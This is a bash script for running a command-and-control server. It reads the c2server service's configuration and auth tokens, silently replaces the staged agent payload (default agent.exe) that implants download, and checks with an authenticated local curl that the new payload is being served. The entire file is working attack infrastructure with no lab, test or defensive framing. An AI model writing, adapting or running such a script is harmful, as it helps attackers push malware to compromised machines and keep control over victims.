#!/bin/bash
# Install a payload as the C2 stage artifact. NO service restart.
# The C2 handleStage handler re-reads the file from disk on every request,
# so replacing the file is immediately effective.
set -euo pipefail

PAYLOAD="${1:?usage: stage_install.sh <payload> <sha256>}"
EXPECT="${2:?usage: stage_install.sh <payload> <sha256>}"

echo "== discover c2server unit =="
UNIT=$(systemctl show c2server -p FragmentPath --value || true)
echo "unit: ${UNIT:-<none>}"
WD=$(systemctl show c2server -p WorkingDirectory --value || true)
[ -z "$WD" ] && WD=/root/c2
echo "workdir: $WD"

ENVS=$( { systemctl show c2server -p Environment --value | tr ' ' '\n';
          systemctl show c2server -p EnvironmentFiles --value | tr ' ' '\n' | sed 's/(.*//' | grep -v '^$' | while read -r f; do [ -f "$f" ] && cat "$f"; done; } )
getenv() { echo "$ENVS" | grep -E "^$1=" | tail -1 | cut -d= -f2- | tr -d '"' || true; }

STAGE_REL="$(getenv STAGE_PAYLOAD_PATH)"; [ -z "$STAGE_REL" ] && STAGE_REL="./bin/agent.exe"
STAGE_PATH="$(getenv C2_STAGE_PATH)"; [ -z "$STAGE_PATH" ] && STAGE_PATH="/stage/agent"
TOK="$(getenv STAGE_AUTH_TOKEN)"; [ -z "$TOK" ] && TOK="$(getenv ADMIN_TOKEN)"
case "$STAGE_REL" in /*) TARGET="$STAGE_REL";; *) TARGET="$WD/${STAGE_REL#./}";; esac
echo "stage_rel: $STAGE_REL"
echo "stage_path: $STAGE_PATH"
echo "target: $TARGET"

echo "== install =="
mkdir -p "$(dirname "$TARGET")"
if [ -f "$TARGET" ]; then cp -p "$TARGET" "$TARGET.bak-$(date -u +%Y%m%dT%H%M%SZ)"; fi
install -m 0755 "$PAYLOAD" "${TARGET}.new"
mv -f "${TARGET}.new" "$TARGET"
sha256sum "$TARGET"
echo "$EXPECT  $TARGET" | sha256sum -c - >/dev/null && echo "disk sha256: MATCH"

echo "== verify served bytes (no restart) =="
PORT="$(systemctl show c2server -p ExecStart --value | grep -oE '[^ ]:[0-9]{2,5}' | head -1 | tr -d ':' || true)"
[ -z "$PORT" ] && PORT=8443
OUT=$(mktemp)
if curl -sk -m 60 -H "X-Auth-Token: ${TOK}" "https://127.0.0.1:${PORT}${STAGE_PATH}" -o "$OUT"; then
  echo "served size: $(stat -c%s "$OUT")"
  sha256sum "$OUT"
  echo "$EXPECT  $OUT" | sha256sum -c - >/dev/null && echo "served sha256: MATCH" || echo "served sha256: MISMATCH"
else
  echo "served fetch: FAILED"
fi
rm -f "$OUT"
rm -f "$PAYLOAD"
echo "install done"
